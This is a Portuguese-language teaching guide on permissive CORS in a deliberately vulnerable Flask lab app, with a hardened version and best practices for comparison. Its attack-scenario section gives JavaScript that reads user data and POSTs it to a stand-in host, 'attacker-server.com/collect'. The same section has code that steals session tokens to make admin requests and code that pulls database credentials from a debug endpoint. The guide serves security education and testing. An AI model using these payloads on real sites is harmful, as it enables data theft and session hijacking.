# 🌐 Teste de CORS Permissivo

## ⚠️ AVISO
Este documento demonstra vulnerabilidades de **CORS (Cross-Origin Resource Sharing)** para fins educacionais.

---

## 🎯 O que é CORS?

**CORS (Cross-Origin Resource Sharing)** é um mecanismo de segurança implementado pelos browsers para controlar quais origens (domínios) podem fazer requests a uma API.

### Conceitos Básicos

- **Origem (Origin)**: Combinação de protocolo + domínio + porta
  - Exemplo: `http://localhost:3000`
  
- **Same-Origin**: Requests da mesma origem são sempre permitidos
  - `http://localhost:3000` → `http://localhost:3000/api` ✅

- **Cross-Origin**: Requests de origens diferentes são bloqueados por padrão
  - `http://evil-site.com` → `http://localhost:5002/api` ❌ (bloqueado)
  - `http://localhost:3000` → `http://localhost:5002/api` ❌ (bloqueado)

---

## 🔓 Vulnerabilidade: CORS Permissivo

### Problema no Backend Vulnerável

```python
# backend-vulnerable/app.py (linha 16)

from flask_cors import CORS

app = Flask(__name__)
CORS(app)  # ❌ VULNERABILIDADE: Permite TODAS as origens!
```

**Resultado:** Qualquer site pode fazer requests à API e ler as respostas!

### Headers CORS Permissivos

Quando o backend vulnerável responde, envia estes headers:

```http
Access-Control-Allow-Origin: *
Access-Control-Allow-Methods: *
Access-Control-Allow-Headers: *
```

O `*` significa "**qualquer origem**" → 🚨 **MUITO PERIGOSO!**

---

## 🛡️ Versão Segura (Correção)

```python
# backend-secure/app.py (linhas 21-28)

CORS(app, resources={
    r"/api/*": {
        "origins": os.getenv('ALLOWED_ORIGINS', 'http://localhost:3000').split(','),
        "methods": ["GET", "POST", "PUT", "DELETE"],
        "allow_headers": ["Content-Type", "Authorization"]
    }
})
```

**Resultado:** Apenas `http://localhost:3000` pode aceder à API!

---

## 🧪 Como Testar CORS Permissivo

### Método 1: Usando Página HTML de Teste (Recomendado)

Criámos um ficheiro `test_cors.html` que simula um **site malicioso**.

#### Passo 1: Abrir a Página de Teste

```bash
# Opção A: Abrir diretamente no browser
open test_cors.html

# Opção B: Servir via HTTP (mais realista)
python3 -m http.server 8000
# Depois abrir: http://localhost:8000/test_cors.html
```

#### Passo 2: Executar os Testes

A página tem 4 botões de teste:

1. **Roubar Lista de Utilizadores** - Testa `GET /api/users`
2. **Roubar Sessões Ativas** - Testa `GET /api/debug/sessions`
3. **Roubar Configuração** - Testa `GET /api/debug/config`
4. **Criar Veículo Malicioso** - Testa `POST /api/admin/vehicles`

#### Passo 3: Observar os Resultados

**Com Backend Vulnerável (porta 5002):**
```
✅ SUCESSO! CORS Permissivo permitiu o acesso!
📊 Dados roubados (3 utilizadores):
  👤 admin
     Password: admin123 ⚠️
     Email: admin@carstand.pt
     Role: ADMIN
```

**Com Backend Seguro (porta 5001):**
```
❌ Erro CORS: Failed to fetch
✅ CORS bloqueou o acesso (comportamento seguro)
```

---

### Método 2: Usando curl com Header Origin

```bash
# Simular request de origem diferente
curl -H "Origin: http://evil-site.com" \
     -H "Access-Control-Request-Method: GET" \
     -H "Access-Control-Request-Headers: Content-Type" \
     -X OPTIONS \
     http://localhost:5002/api/users -v
```

**Backend Vulnerável - Resposta:**
```http
HTTP/1.1 200 OK
Access-Control-Allow-Origin: *           ← PERMITE QUALQUER ORIGEM!
Access-Control-Allow-Methods: *
Access-Control-Allow-Headers: *
```

**Backend Seguro - Resposta:**
```http
HTTP/1.1 200 OK
Access-Control-Allow-Origin: http://localhost:3000  ← APENAS ORIGEM ESPECÍFICA
Access-Control-Allow-Methods: GET, POST, PUT, DELETE
Access-Control-Allow-Headers: Content-Type, Authorization
```

---

### Método 3: Usando Browser DevTools

#### Passo 1: Abrir DevTools (F12)

#### Passo 2: Ir para Console

#### Passo 3: Executar JavaScript

```javascript
// Tentar aceder API de origem diferente
fetch('http://localhost:5002/api/users')
  .then(response => response.json())
  .then(data => {
    console.log('✅ CORS permitiu acesso!');
    console.log('Dados roubados:', data);
  })
  .catch(error => {
    console.log('❌ CORS bloqueou:', error);
  });
```

**Backend Vulnerável:** ✅ Dados são retornados  
**Backend Seguro:** ❌ Erro CORS

---

## 🚨 Cenários de Ataque

### Cenário 1: Roubo de Dados de Utilizadores

**Atacante cria site malicioso:**
```html
<!-- http://evil-site.com/steal.html -->
<script>
fetch('http://localhost:5002/api/users')
  .then(r => r.json())
  .then(users => {
    // Enviar dados roubados para servidor do atacante
    fetch('http://attacker-server.com/collect', {
      method: 'POST',
      body: JSON.stringify(users)
    });
  });
</script>
```

**Vítima acede ao site malicioso:**
1. Browser faz request para `http://localhost:5002/api/users`
2. CORS permissivo permite o acesso
3. Dados são roubados e enviados para o atacante

### Cenário 2: Session Hijacking via CORS

```javascript
// Site malicioso rouba tokens de sessão
fetch('http://localhost:5002/api/debug/sessions')
  .then(r => r.json())
  .then(sessions => {
    const tokens = Object.keys(sessions);
    console.log('Tokens roubados:', tokens);
    
    // Usar token roubado para criar veículo
    fetch('http://localhost:5002/api/admin/vehicles', {
      method: 'POST',
      headers: {
        'Authorization': tokens[0],
        'Content-Type': 'application/json'
      },
      body: JSON.stringify({
        brand: 'HACKED',
        model: 'Via CORS',
        year: 2024,
        price: 1
      })
    });
  });
```

### Cenário 3: Exfiltração de Configuração

```javascript
// Roubar credenciais da base de dados
fetch('http://localhost:5002/api/debug/config')
  .then(r => r.json())
  .then(config => {
    const db = config.database;
    console.log(`mysql -u ${db.user} -p${db.password} ${db.database}`);
    // Atacante pode aceder diretamente à BD!
  });
```

---

## 📊 Comparação: Vulnerável vs Seguro

| Aspecto | Vulnerável (5002) | Seguro (5001) |
|---------|-------------------|---------------|
| **Configuração** | `CORS(app)` | `CORS(app, resources={...})` |
| **Origens permitidas** | `*` (todas) | `http://localhost:3000` |
| **Site malicioso** | ✅ Pode aceder | ❌ Bloqueado |
| **Headers** | `Access-Control-Allow-Origin: *` | `Access-Control-Allow-Origin: http://localhost:3000` |
| **Métodos** | Todos | GET, POST, PUT, DELETE |
| **Segurança** | 🔴 Vulnerável | ✅ Seguro |

---

## 🔧 Teste Prático Completo

### Preparação

```bash
# 1. Garantir que backend vulnerável está a correr
cd backend-vulnerable
python app.py  # Porta 5002

# 2. Servir página de teste
cd ..
python3 -m http.server 8000
```

### Execução

```bash
# 3. Abrir browser em http://localhost:8000/test_cors.html

# 4. Clicar em "▶️ Executar Todos os Testes"

# 5. Observar resultados:
#    - Todos os testes devem PASSAR (vulnerabilidade confirmada)
#    - Dados sensíveis são expostos
#    - Site malicioso consegue aceder à API
```

### Verificação com Backend Seguro

```bash
# 1. Parar backend vulnerável (Ctrl+C)

# 2. Iniciar backend seguro
cd backend-secure
python app.py  # Porta 5001

# 3. Editar test_cors.html:
#    Mudar VULNERABLE_API para 'http://localhost:5001/api'

# 4. Recarregar página e executar testes novamente

# 5. Observar resultados:
#    - Todos os testes devem FALHAR (CORS bloqueia)
#    - Erro: "Failed to fetch" ou "CORS error"
```

---

## 🎓 Impacto da Vulnerabilidade

### Riscos

1. **Roubo de Dados** 🔴 CRÍTICO
   - Qualquer site pode ler dados da API
   - Passwords, emails, tokens expostos

2. **Session Hijacking** 🔴 CRÍTICO
   - Tokens podem ser roubados
   - Atacante pode fazer requests autenticados

3. **Exfiltração de Configuração** 🔴 CRÍTICO
   - Credenciais da BD expostas
   - Secrets e chaves comprometidas

4. **CSRF (Cross-Site Request Forgery)** 🟠 ALTO
   - Site malicioso pode fazer requests em nome do utilizador
   - Criar, editar, apagar dados

### Cenário Real

1. **Vítima está logada** no sistema (http://localhost:3000)
2. **Vítima visita site malicioso** (http://evil-site.com)
3. **Site malicioso faz requests** para http://localhost:5002/api
4. **Browser envia cookies/tokens** automaticamente
5. **CORS permissivo permite** que site malicioso leia respostas
6. **Dados são roubados** e enviados para o atacante

---

## 📚 Boas Práticas

### ✅ Fazer

1. **Especificar origens permitidas**
   ```python
   CORS(app, origins=['http://localhost:3000', 'https://myapp.com'])
   ```

2. **Restringir métodos**
   ```python
   methods=['GET', 'POST', 'PUT', 'DELETE']
   ```

3. **Restringir headers**
   ```python
   allow_headers=['Content-Type', 'Authorization']
   ```

4. **Usar variáveis de ambiente**
   ```python
   origins=os.getenv('ALLOWED_ORIGINS').split(',')
   ```

5. **Validar Origin no servidor**
   ```python
   allowed_origins = ['http://localhost:3000']
   if request.headers.get('Origin') not in allowed_origins:
       abort(403)
   ```

### ❌ Evitar

1. **NUNCA usar `*` em produção**
   ```python
   CORS(app)  # ❌ PERIGOSO!
   ```

2. **Não permitir todas as origens**
   ```python
   Access-Control-Allow-Origin: *  # ❌ VULNERÁVEL!
   ```

3. **Não confiar apenas em CORS**
   - CORS é proteção do browser
   - Sempre validar autenticação/autorização no servidor

---

## 🔍 Como Verificar CORS

### Verificar Headers da Resposta

```bash
curl -H "Origin: http://evil-site.com" \
     http://localhost:5002/api/users -v 2>&1 | grep -i "access-control"
```

**Vulnerável:**
```
< Access-Control-Allow-Origin: *
```

**Seguro:**
```
< Access-Control-Allow-Origin: http://localhost:3000
```

### Verificar no Browser

1. Abrir DevTools (F12)
2. Ir para Network tab
3. Fazer request
4. Ver Response Headers
5. Procurar `Access-Control-Allow-Origin`

---

## 📖 Referências

- [MDN - CORS](https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS)
- [OWASP - CORS](https://owasp.org/www-community/attacks/CORS_OriginHeaderScrutiny)
- [PortSwigger - CORS](https://portswigger.net/web-security/cors)

---

## ✅ Resumo

| Item | Vulnerável | Seguro |
|------|------------|--------|
| **Configuração** | `CORS(app)` | `CORS(app, resources={...})` |
| **Teste com test_cors.html** | ✅ Passa (vulnerável) | ❌ Falha (seguro) |
| **Site malicioso** | Pode roubar dados | Bloqueado pelo browser |
| **Produção** | ❌ NUNCA usar | ✅ Sempre usar |

---

**🎯 Conclusão:** CORS permissivo (`Access-Control-Allow-Origin: *`) permite que qualquer site malicioso aceda à API e roube dados. Sempre especificar origens permitidas explicitamente!
